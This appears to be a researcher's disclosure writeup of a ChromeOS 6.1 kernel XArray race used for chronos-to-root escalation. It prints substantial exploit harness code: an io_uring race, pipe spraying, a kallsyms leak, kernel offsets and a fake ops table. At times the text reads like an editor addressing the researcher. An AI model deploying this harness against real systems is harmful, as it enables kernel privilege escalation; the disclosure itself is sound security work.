---
icon: chrome
cover: ../../.gitbook/assets/photo_2026-12-01_23-59-08.jpg
coverY: 268.6429587482219
coverHeight: 317
---

# The XArray Race: How a Missing Lock Led to Kernel Privilege Escalation on ChromeOS

I found a kernel race in ChromeOS's XArray implementation that led to a local privilege escalation from an unprivileged `chronos` process to root.

No user interaction. No application-level vulnerability. No special privileges required to start the attack.

The affected target was ChromeOS's 6.1.x kernel, specifically R150, R151, R152 and R153.

The underlying problem was a Use-After-Free in `lib/xarray.c`. A concurrent iterator and erase operation could race over the same `xa_node`. The reported exploitation chain used heap reclaim and a pipe-buffer callback to turn that memory corruption into kernel privilege escalation.

I received **$3,000 from Google's ChromeOS Vulnerability Reward Program** for the finding.

Let's break down what was happening, where the race lived, how the PoC is structured, and what the proposed fix changes.

> **A note about the published PoC:** The standalone `poc_xarray_lpe.c` supplied with this writeup contains the race harness and partial exploitation scaffolding. It does not contain every component needed to independently reproduce the complete root-escalation chain. I'll distinguish the reported end-to-end result from what the attached source actually implements.

***

### 1. What are we actually attacking?

Before looking at `xas_descend()`, we need to understand the kernel objects involved.

Not a complete Linux kernel lecture. Just the pieces that matter here.

#### 1.1 The `chronos` user

ChromeOS runs processes with different privileges.

A normal user-space process does not have unrestricted kernel access. Its permissions, system calls, namespaces and other security restrictions limit what it can do.

The `chronos` account is the normal user context relevant to this attack.

An attacker who already has the ability to execute a local program as `chronos` should not be able to modify kernel credentials or become root.

That's the security boundary this vulnerability crossed.

The interesting part is that the initial attack does not require an already-privileged process. The reported exploit starts with an ordinary unprivileged process.

#### 1.2 XArray: where the interesting memory lives

Linux uses XArray to manage indexed collections of pointers and values.

Think of it as a radix-tree-like structure that makes it efficient to find an entry using an index.

Instead of allocating one enormous array for every possible index, the kernel organizes entries into nodes.

For this vulnerability, the important structure is:

```
struct xa_node
```

An XArray can be involved in managing collections such as registered files associated with `io_uring`.

Why does that matter?

Because the object we're racing is not arbitrary user memory. It's a kernel-managed node that can be allocated, traversed and eventually freed by different operations.

If one thread is still using a node while another thread frees it, things become dangerous very quickly.

#### 1.3 What is `xa_lock`?

XArray uses `xa_lock` to protect operations that modify or access shared XArray state.

Think of it as a synchronization mechanism.

One CPU modifying an entry should not be allowed to invalidate another CPU's assumptions while that CPU is accessing the same structure.

There are also lockless XArray traversal paths for performance reasons.

Lockless does not mean that memory lifetime is irrelevant. The kernel still needs to make sure that objects being traversed remain valid for the duration of the access.

That's the critical distinction.

The problem reported here involved an iterator accessing an `xa_node` while another operation could erase and free that node.

#### 1.4 Why `io_uring`?

`io_uring` is Linux's asynchronous I/O interface.

It allows applications to register resources, including file descriptors, for repeated use.

Two operations are relevant:

```
IORING_REGISTER_FILES
IORING_UNREGISTER_FILES
```

The first registers files with an `io_uring` instance.

The second unregisters them.

The reported attack uses these operations to exercise the registered-file table's XArray-backed storage.

The idea is straightforward:

* One execution path repeatedly traverses the registered-file structure.
* Another execution path repeatedly unregisters entries.
* Both paths operate on related XArray state.

That creates the conditions for the reported race.

#### 1.5 The slab allocator and heap reclaim

Now we get to the exploitation side.

The kernel doesn't request arbitrary memory from the system every time it needs a small object.

It uses allocators such as SLUB, which manage memory through size-class caches.

For example, a freed object can return to a cache and later be reused for another allocation belonging to the same compatible cache.

This is useful for performance.

It's also why heap shaping matters during exploitation.

Suppose an object is freed while another allocation of a compatible size arrives.

The allocator may reuse that freed memory for the new object.

That's the basic idea behind reclaiming a freed kernel allocation.

The reported chain used a pipe-related allocation as its reclaim target.

One correction worth keeping in mind: the uploaded source defines `PIPE_BUF_SIZE` as 1024, but that constant alone does not establish the actual allocation size of the kernel's pipe metadata. The allocation layout has to be verified against the target kernel.

#### 1.6 `pipe_buf_operations` and `.release`

Pipe buffers have associated operations.

Those operations are represented by a function-pointer table called:

```
struct pipe_buf_operations
```

Among its callbacks is:

```
.release
```

The release callback is involved when a pipe buffer is released.

Why is this interesting?

Because a corrupted callback pointer can turn a memory corruption bug into a control-flow problem.

Instead of simply corrupting a data field, an attacker may influence which kernel function gets called when the object is released.

That's the primitive the reported exploitation chain was trying to reach.

#### 1.7 The classic credential-changing idiom

You've probably seen this pattern in Linux kernel exploits:

```
commit_creds(prepare_kernel_cred(NULL));
```

What does it actually do?

`prepare_kernel_cred(NULL)` prepares a new set of credentials based on the kernel's initial credentials.

`commit_creds()` installs those credentials for the currently executing task.

In practical terms, when called successfully in the correct kernel context, this can give the current process root credentials.

It's not magic. It's two kernel functions doing two different jobs.

The challenge is getting execution into the appropriate kernel context with the correct calling convention and control flow.

***

## 2. The actual vulnerability: the XArray race

The reported issue was in:

`lib/xarray.c`

Affected ChromeOS kernel branch:

`chromeos-6.1.x`

The relevant function:

```
xas_descend()
```

The underlying problem was a missing synchronization step around access to an XArray entry.

#### 2.1 What was going wrong?

The reported sequence looks like this:

1. An iterator begins traversing the XArray.
2. It obtains an `xa_node` pointer.
3. It attempts to read an entry from that node.
4. Concurrently, another operation removes the relevant entry.
5. The removal path can free the node.
6. The iterator can end up accessing memory whose lifetime is no longer guaranteed.

That's the UAF.

Here's the important distinction: the pointer value itself may still look perfectly valid. The memory behind that pointer has already been released.

The allocator is free to reuse it.

And once that happens, the iterator is no longer necessarily interacting with the original XArray node.

#### 2.2 The problematic access

The supplied suggested patch shows the original access as:

```
void *entry = xa_entry(xas->xa, node, offset);
```

The concern is not that `xa_entry()` is inherently unsafe.

The concern is the synchronization and object-lifetime guarantees around the `node` being accessed.

The iterator must not access an object while another CPU is concurrently invalidating or freeing it without the required protection.

#### 2.3 The suggested change

This is the proposed change from the supplied patch:

```
 static void *xas_descend(struct xa_state *xas, struct xa_node *node)
 {
        unsigned int offset = xas_offset(xas, node, xas->xa_shift);
-       void *entry = xa_entry(xas->xa, node, offset);
+       unsigned long flags;
+       void *entry;
+
+       xa_lock_irqsave(xas->xa, flags);
+       entry = xa_entry(xas->xa, node, offset);
+       xa_unlock_irqrestore(xas->xa, flags);

        if (xa_is_sibling(entry)) {
                offset = xa_to_sibling(entry);
```

The proposed change does three things:

**First:** it introduces the lock flags variable.

```
unsigned long flags;
```

This holds the interrupt state required by the `irqsave` locking operation.

**Second:** it acquires the XArray lock.

```
xa_lock_irqsave(xas->xa, flags);
```

This serializes the protected access against operations using the same lock.

**Third:** it reads the entry and releases the lock.

```
entry = xa_entry(xas->xa, node, offset);
xa_unlock_irqrestore(xas->xa, flags);
```

The intended goal is to prevent a concurrent XArray update from changing the relevant state during that read.

#### Important patch limitation

The patch you supplied is explicitly labelled as an illustrative suggested fix.

Its hunk header contains placeholder coordinates:

```
@@ -xxx,7 +xxx,13 @@
```

It also contains placeholder Git blob IDs.

So this is not a verified, directly applyable upstream patch.

There's another detail worth checking: acquiring the lock inside `xas_descend()` must actually protect the lifetime of the `node` passed into the function. If that node was already freed before the lock was acquired, locking only around `xa_entry()` would not independently solve that earlier lifetime problem.

The exact upstream stable-kernel change and its surrounding locking/RCU context are needed to establish that completely.

I would publish this as the **suggested locking change**, not claim that this exact illustrative diff is the verified upstream backport.

***

### 3. PoC analysis: what the source actually does

This is the important part.

The PoC is structured around several independent pieces:

* Kernel symbol preparation.
* Fake operation-table setup.
* Pipe creation and data spraying.
* Concurrent iterator and unregister threads.
* A reclaim heuristic.
* A final UID check.

Let's go through the actual functions.

#### 3.1 Global configuration

The source defines:

```
#define RACE_THREADS     6
#define SPRAY_PIPES      256
#define RACE_TIMEOUT_SEC 45
```

The intention is to run three iterator threads and three unregister threads.

There are 256 pipe instances.

The race monitor has a 45-second timeout.

The main shared state is:

```
static volatile int g_race_won = 0;
static volatile int g_stop = 0;
static volatile uint64_t g_uaf_kptr = 0;

static int g_uring_fd = -1;
```

`g_race_won` indicates that the harness believes it has detected a successful reclaim.

`g_stop` controls the worker loops.

`g_uaf_kptr` stores a value that the code's pointer heuristic identifies as a possible kernel pointer.

One technical note: `volatile` does not make these variables properly synchronized between threads. It is not a replacement for C atomics or pthread synchronization primitives.

#### 3.2 Kernel base handling

The source contains:

```
static uint64_t g_kernel_base = 0;
static uint64_t g_commit_creds = 0;
static uint64_t g_prepare_kernel_cred = 0;
```

It also defines R152-specific offsets:

```
#define OFF_COMMIT_CREDS_R152        0xb22d0ULL
#define OFF_PREPARE_KERNEL_CRED_R152 0xb2040ULL
```

The intention is to derive the absolute symbol addresses from a kernel base.

The lookup function is:

```
static int leak_kernel_base_kallsyms(void)
{
    FILE *f = fopen("/proc/kallsyms", "r");
    if (!f)
        return -1;

    char line[256], sym[128];
    uint64_t addr;
    char type;

    while (fgets(line, sizeof(line), f)) {
        if (sscanf(line, "%lx %c %127s",
                   &addr, &type, sym) != 3)
            continue;

        if (strcmp(sym, "_text") == 0 ||
            strcmp(sym, "startup_64") == 0) {
            g_kernel_base = addr & ~0x1FFFFFULL;
            fclose(f);
            return 0;
        }
    }

    fclose(f);
    return -1;
}
```

It opens `/proc/kallsyms`, scans symbols and looks for `_text` or `startup_64`.

The address is then aligned down to a 2 MB boundary.

The next function resolves the symbols:

```
static void resolve_symbols(void)
{
    if (!g_kernel_base)
        return;

    g_commit_creds =
        g_kernel_base + OFF_COMMIT_CREDS_R152;

    g_prepare_kernel_cred =
        g_kernel_base + OFF_PREPARE_KERNEL_CRED_R152;
}
```

One limitation: the source contains R152 offsets, not independently verified offsets for all four releases.

The comments themselves say to verify the addresses on the target.

#### 3.3 Fake operations table

Next:

```
static uint8_t *g_fake_ops = NULL;

#define FAKE_OPS_SIZE 0x1000
```

The setup function allocates a user-space mapping:

```
static void setup_fake_ops(void)
{
    g_fake_ops = mmap(NULL, FAKE_OPS_SIZE,
                      PROT_READ | PROT_WRITE,
                      MAP_ANONYMOUS | MAP_PRIVATE,
                      -1, 0);

    if (g_fake_ops == MAP_FAILED) {
        perror("mmap fake_ops");
        return;
    }

    memset(g_fake_ops, 0, FAKE_OPS_SIZE);
}
```

The intended idea is to construct a table resembling `pipe_buf_operations`.

The code then writes:

```
uint64_t *ops = (uint64_t *)g_fake_ops;

ops[0] = 0;
ops[1] = g_prepare_kernel_cred;
ops[2] = 0;
ops[3] = 0;
```

The second entry is intended to represent `.release`.

Here's an important gap in this implementation.

The table is allocated in user space. The source does not demonstrate how a kernel `pipe_buffer` gets a valid reference to this mapping.

Also, the callback currently points to `prepare_kernel_cred`, not to a complete routine that executes:

```
commit_creds(prepare_kernel_cred(NULL));
```

`prepare_kernel_cred()` alone prepares credentials. It does not install them.

The file also contains `g_kshellcode`, but that byte array is not installed, executed or connected to the fake operations table. Its commented-out indirect calls are not actual machine instructions.

So this function demonstrates a proposed table layout, not a completed kernel callback hijack.

#### 3.4 Pipe creation and spraying

Here's the actual spray function:

```
static void spray_pipes(void)
{
    int success = 0;

    for (int i = 0; i < SPRAY_PIPES; i++) {
        int pfd[2];

        if (pipe(pfd) < 0)
            continue;

        g_spray_pipe_r[i] = pfd[0];
        g_spray_pipe_w[i] = pfd[1];

        uint8_t payload[64];
        memset(payload, 0, sizeof(payload));

        uint64_t fake_ops_addr =
            (uint64_t)(uintptr_t)g_fake_ops;

        memcpy(payload, &fake_ops_addr, 8);

        uint64_t page_pattern =
            0xDEADBEEFCAFEBABEULL + i;

        memcpy(payload + 8, &page_pattern, 8);

        uint32_t len = PIPE_BUF_SIZE;
        memcpy(payload + 16, &len, 4);

        uint32_t flags = 0x10;
        memcpy(payload + 20, &flags, 4);

        write(pfd[1], payload, sizeof(payload));
        success++;
    }

    printf("[+] Sprayed %d pipe_buffers\n", success);
}
```

The intended purpose is to populate pipe-related kernel allocations while placing recognizable data into each pipe.

But here's where the actual implementation matters.

The `write()` call writes bytes into the pipe's data buffer.

It does not directly overwrite the kernel's `pipe_buffer` metadata.

That metadata is managed by the kernel. Writing the value of `g_fake_ops` as the first eight bytes of pipe data does not automatically change the kernel's `ops` pointer.

Also, there is no `splice()` call anywhere in the uploaded source.

The source uses `pipe()` and `write()`.

Therefore, I would not describe this particular function as a demonstrated `splice()`-based metadata overwrite. That would be describing an implementation that isn't present in the file.

#### 3.5 Reclaim detection

The next function is:

```
static int check_reclaim(void)
{
    char buf[128];

    for (int i = 0; i < SPRAY_PIPES; i++) {
        if (g_spray_pipe_r[i] < 0)
            continue;

        int n = read(g_spray_pipe_r[i], buf, sizeof(buf));

        if (n < 8)
            continue;

        uint64_t *ptrs = (uint64_t *)buf;

        for (int j = 0; j < n / 8; j++) {
            if ((ptrs[j] & 0xffff000000000000ULL) ==
                0xffff000000000000ULL) {

                printf("[+] Kernel ptr in pipe_buf slot %d: 0x%016lx\n",
                       i, ptrs[j]);

                g_uaf_kptr = ptrs[j];
                return 1;
            }
        }
    }

    return 0;
}
```

The idea is to search for a value in the canonical kernel-address range.

But there is a problem.

`read()` reads the pipe's contents. Those contents were populated by the earlier `write()` call.

This is not a direct read of the kernel's `pipe_buffer` metadata.

So finding a kernel-looking value in this buffer would not, by itself, establish that an `xa_node` was reclaimed.

In the current implementation, this function is a heuristic, not a reliable UAF detector.

There is another subtlety: reading all the available pipe data consumes that data. The later close-based trigger therefore cannot simply assume that the same populated pipe buffers are still available for release.

#### 3.6 Iterator thread

Now let's look at the first side of the race.

```
static void *thread_iterator(void *arg)
{
    (void)arg;

    if (g_uring_fd < 0)
        return NULL;

    char fdinfo_path[64];

    snprintf(fdinfo_path, sizeof(fdinfo_path),
             "/proc/self/fdinfo/%d", g_uring_fd);

    char buf[512];

    while (!g_stop && !g_race_won) {

        int fd = open(fdinfo_path, O_RDONLY);

        if (fd >= 0) {
            read(fd, buf, sizeof(buf));
            close(fd);
        }

        int dup_fd = dup(g_uring_fd);

        if (dup_fd >= 0)
            close(dup_fd);

        sched_yield();
    }

    return NULL;
}
```

The intended trigger is the repeated `fdinfo` read.

According to the reported attack path, this exercises XArray iteration through `xas_find()`.

The thread keeps opening the relevant fdinfo entry, reading it and closing it.

The `dup()` call adds more descriptor activity.

However, duplicating the `io_uring` file descriptor should not be confused with modifying the io\_uring registered-files XArray. The source comment claims that relationship, but the code does not establish it.

The `sched_yield()` call simply gives the scheduler an opportunity to run another thread.

There is no barrier or carefully controlled synchronization point here.

#### 3.7 Freer thread

The other side repeatedly registers and unregisters files:

```
static void *thread_freer(void *arg)
{
    (void)arg;

    int reg_fds[8];

    for (int i = 0; i < 8; i++)
        reg_fds[i] = open("/dev/null", O_RDONLY);

    while (!g_stop && !g_race_won) {

        if (g_uring_fd >= 0) {

            io_uring_register(
                g_uring_fd,
                IORING_REGISTER_FILES,
                reg_fds,
                8
            );

            io_uring_register(
                g_uring_fd,
                IORING_UNREGISTER_FILES,
                NULL,
                0
            );
        }

        sched_yield();
    }

    for (int i = 0; i < 8; i++)
        if (reg_fds[i] >= 0)
            close(reg_fds[i]);

    return NULL;
}
```

The registration operation creates or populates the registered-file state.

The unregister operation removes it.

That's the operation pair used to exercise the allocation/free side of the reported race.

Notice that the return values of both `io_uring_register()` calls are ignored.

This matters when discussing reliability: a loop attempting an operation is not the same as proving every operation successfully modified the intended XArray node.

#### 3.8 Thread scheduling and race timing

The main function creates six workers:

```
for (int i = 0; i < RACE_THREADS; i++) {
    if (i < RACE_THREADS / 2)
        pthread_create(&threads[i], NULL,
                       thread_iterator, NULL);
    else
        pthread_create(&threads[i], NULL,
                       thread_freer, NULL);
}
```

Three iterator threads.

Three freer threads.

The main thread monitors the attempt for up to 45 seconds.

At the three-second mark, it closes the pipe write ends and performs one reclaim check.

```
if (t == 3 && !reclaimed) {
    close_spray_write_ends();
    sleep(1);

    if (check_reclaim()) {
        reclaimed = 1;
        g_race_won = 1;
    }
}
```

The interesting part here is that the code does not implement a continuous reclaim-check loop.

It performs one check at that point.

There is no explicit CPU pinning, no custom timing barrier and no atomic coordination between worker threads.

That is what the attached implementation actually contains.

#### 3.9 The final trigger

The final function is:

```
static int trigger_lpe(void)
{
    printf("[*] Triggering LPE via corrupted pipe_buf->ops->release...\n");

    for (int i = 0; i < SPRAY_PIPES; i++) {

        if (g_spray_pipe_r[i] >= 0) {
            close(g_spray_pipe_r[i]);
            g_spray_pipe_r[i] = -1;

            if (getuid() == 0) {
                printf("[+] ROOT after closing spray pipe %d\n", i);
                return 1;
            }
        }
    }

    return 0;
}
```

The intended design is that closing a pipe causes its buffer-release path to run.

If a pipe buffer's operation pointer has been corrupted, that release path would be where the callback hijack occurs.

The code then checks:

```
getuid() == 0
```

That's a reasonable way to check the process's real UID after a successful credential change.

But the uploaded source does not actually establish that the pipe's kernel metadata contains the fake operations pointer.

It also does not demonstrate the complete callback chain into `commit_creds()`.

So this function implements the final _attempted trigger and UID check_, not proof that the uploaded standalone source achieves root.

#### 3.10 What happens in `main()`?

The program:

1. Parses command-line arguments.
2. Checks whether it is already running as root.
3. Reads the kernel release using `uname()`.
4. Attempts to resolve kernel symbols.
5. Creates the fake operations mapping.
6. Initializes `io_uring`.
7. Creates the pipe spray.
8. Starts six worker threads.
9. Runs the race monitor.
10. Joins the workers.
11. Attempts the final LPE trigger if symbol addresses are available.

The relevant initialization is:

```
struct io_uring_params params;
memset(&params, 0, sizeof(params));

g_uring_fd = io_uring_setup(32, &params);

if (g_uring_fd < 0) {
    printf("[-] io_uring_setup failed (errno %d)\n", errno);
    return 1;
}
```

If `io_uring_setup()` fails, the attempt ends.

If the race detector doesn't report success within the timeout, the program returns an error.

One other implementation issue: the global pipe descriptor arrays are zero-initialized, not initialized to `-1`. Failed pipe allocations can therefore leave entries looking like valid descriptor zero.

#### 3.11 Reliability: what can actually be claimed?

The reported reliability is approximately **65–80% per attempt on R150–R153**.

That is the result you supplied from your testing.

However, the attached C file does not calculate a success percentage.

It runs one attempt with a 45-second timeout. It does not have a retry counter, a success/attempt counter or an automated reliability benchmark.

I would report the measured 65–80% as the observed result from your testing, while keeping it separate from what this particular source measures.

***

### 4. Race condition flow

Here's the reported attack path at a high level.

```
flowchart TD
    subgraph A["Iterator side"]
        A1["Repeated fdinfo reads"]
        A2["XArray traversal"]
        A3["xas_find()"]
        A1 --> A2 --> A3
    end

    subgraph B["Free side"]
        B1["IORING_REGISTER_FILES"]
        B2["IORING_UNREGISTER_FILES"]
        B3["xa_erase()"]
        B1 --> B2 --> B3
    end

    A3 --> C["Concurrent access to xa_node"]
    B3 --> C

    C --> D["Reported Use-After-Free"]
    D --> E["Heap reclaim"]
    E --> F["pipe_buf_operations corruption"]
    F --> G["release callback"]
    G --> H["Kernel credential transition"]
    H --> I["commit_creds()"]
    I --> J["uid = 0"]

    style D fill:#8c3030,color:#fff
    style J fill:#286b45,color:#fff
```

This diagram represents the reported exploitation chain.

The attached standalone source implements portions of the iterator/free activity and pipe setup, but does not demonstrate all the transitions in the diagram.

***

### 5. Step-by-step reproduction

The reported target was generic x86\_64 ChromeOS hardware running one of the affected releases.

Use an isolated test device and an environment where you are authorized to test the kernel.

The source provides this build command:

```
gcc -O2 -pthread -o poc_xarray_lpe poc_xarray_lpe.c
```

The intended execution context is an unprivileged `chronos` shell.

A typical workflow is:

1. Enter the ChromeOS shell through an available `crosh` shell session.
2. Transfer the source or compiled binary using your permitted local development workflow.
3. Build the PoC with the compiler command above, if building on the device.
4. Check the kernel release.
5. Run the harness.
6. Inspect the output and check the current identity.

The source documents these execution modes:

```
./poc_xarray_lpe
```

And:

```
./poc_xarray_lpe --kallsyms
```

The second mode attempts to obtain the kernel base using `/proc/kallsyms`, subject to the target's permissions and kernel configuration.

After execution, the expected identity check for a successful end-to-end exploit would be:

```
id
```

A successful result would show UID 0.

**Important:** Those commands describe the supplied harness. The attached version does not, by itself, establish the complete root-escalation path. A failed reclaim check or a non-root UID should not be presented as a successful reproduction.

***

### 6. Impact summary

| Impact                            | Status                         | Explanation                                                                                                                   |
| --------------------------------- | ------------------------------ | ----------------------------------------------------------------------------------------------------------------------------- |
| Local kernel privilege escalation | Reported demonstrated          | The reported full chain achieved `chronos` to root.                                                                           |
| No user interaction               | Reported                       | The attack starts from a locally executing unprivileged process.                                                              |
| Seccomp bypass                    | Not independently demonstrated | Kernel-level execution can undermine process restrictions, but the supplied PoC does not show a separate seccomp-bypass test. |
| dm-verity implications            | Potential security impact      | Root in the running OS is serious, but it does not automatically defeat dm-verity.                                            |
| Verified Boot bypass              | Not demonstrated               | Runtime root does not automatically grant firmware or boot-chain control.                                                     |
| Persistence across reboots        | Not demonstrated               | No persistence mechanism or reboot-survival test appears in the supplied source.                                              |
| Reliability                       | Reported 65–80%                | Researcher-reported testing result; not calculated by the attached harness.                                                   |

#### Why the impact matters

The most important demonstrated security boundary is local privilege escalation into kernel-level control.

That is already serious.

It can compromise the isolation assumptions around an unprivileged process and potentially undermine other security restrictions.

There is a distinction worth making regarding ChromeOS's boot protections.

Verified Boot and dm-verity are designed to protect different parts of the system from unauthorized modification. Obtaining root in the currently running OS does not automatically mean that the firmware verification chain has been bypassed or that verified system partitions can be modified permanently.

Likewise, persistence across reboot needs its own demonstration.

I would keep these as potential consequences rather than claim they were all achieved by this exploit.

***

### 7. The fix

The supplied suggested patch introduces explicit XArray locking around the entry read in `xas_descend()`.

The proposed operation is:

```
unsigned long flags;
void *entry;

xa_lock_irqsave(xas->xa, flags);
entry = xa_entry(xas->xa, node, offset);
xa_unlock_irqrestore(xas->xa, flags);
```

The intention is simple.

Don't let a concurrent operation modify the relevant XArray state while the entry is being read.

The important part is not simply adding another lock because locks are good.

The important part is making sure that the read and the lifetime of the node are protected by the correct synchronization model.

#### What I would test after applying the real upstream fix

**Concurrent register/unregister stress testing**

Run concurrent workloads that repeatedly register and unregister files through `io_uring` while other workers traverse the corresponding state.

**Kernel debug configurations**

Use appropriate kernel debug configurations to catch invalid memory access, lock misuse and synchronization problems.

**Race regression testing**

Repeat the same stress workload across the affected ChromeOS kernel releases and confirm that the vulnerable access no longer occurs.

**Regression coverage**

Make sure ordinary XArray iteration and `io_uring` registration behaviour continue working correctly.

The actual upstream stable-kernel change should be used as the reference for the backport. The supplied patch is an illustrative proposal, not a verified upstream commit.

***

### 8. How I found it

The research had two main phases.

#### Phase 1: Source review

I compared ChromeOS's 6.1.x kernel implementation against the corresponding upstream linux-stable 6.1.y code.

I was looking for differences in XArray's locking and iterator implementation.

The interesting part was `xas_descend()`.

The ChromeOS code was missing the locking change associated with the upstream XArray iterator fix.

That gave me a concrete place to investigate instead of blindly throwing race conditions at random kernel interfaces.

The next step was understanding which operations could concurrently exercise the same registered-file XArray.

That's where `io_uring` became relevant.

#### Phase 2: Turning the race into exploitation

Finding a race condition is one thing.

Getting something useful out of it is another.

The reported exploitation work focused on three problems:

* Creating enough overlap between the iterator and free paths.
* Getting the freed allocation reused in a useful way.
* Turning the memory corruption into a controlled kernel execution primitive.

The pipe-related reclaim technique was the interesting part of the reported chain.

The idea was to reuse the released allocation for pipe-related kernel metadata and reach a callback that would be invoked during buffer release.

That is the difference between saying:

_I found a kernel UAF._

And saying:

_I found a kernel UAF that I could turn into a privilege escalation._

***

### 9. Disclosure and bounty

The vulnerability was reported through Google's ChromeOS Vulnerability Reward Program.

**Affected releases:** ChromeOS R150, R151, R152 and R153.

**Kernel:** ChromeOS 6.1.x.

**Component:** `lib/xarray.c`.

**Vulnerability type:** Local Privilege Escalation.

**Testing platform:** Generic x86\_64 ChromeOS hardware.

**Public disclosure:** Around November 30, 2026.

**Researcher credit:** `sn0xsharma`.

I also submitted a suggested fix alongside the vulnerability report.

The bounty received for this finding was:

## $3,000

***

### 10. Closing

The vulnerable code came down to an XArray synchronization problem.

The interesting work was finding the race, understanding the object lifetime issue, and turning the reported memory corruption into a kernel privilege-escalation chain.

One missing synchronization step. A much bigger problem than it looked.
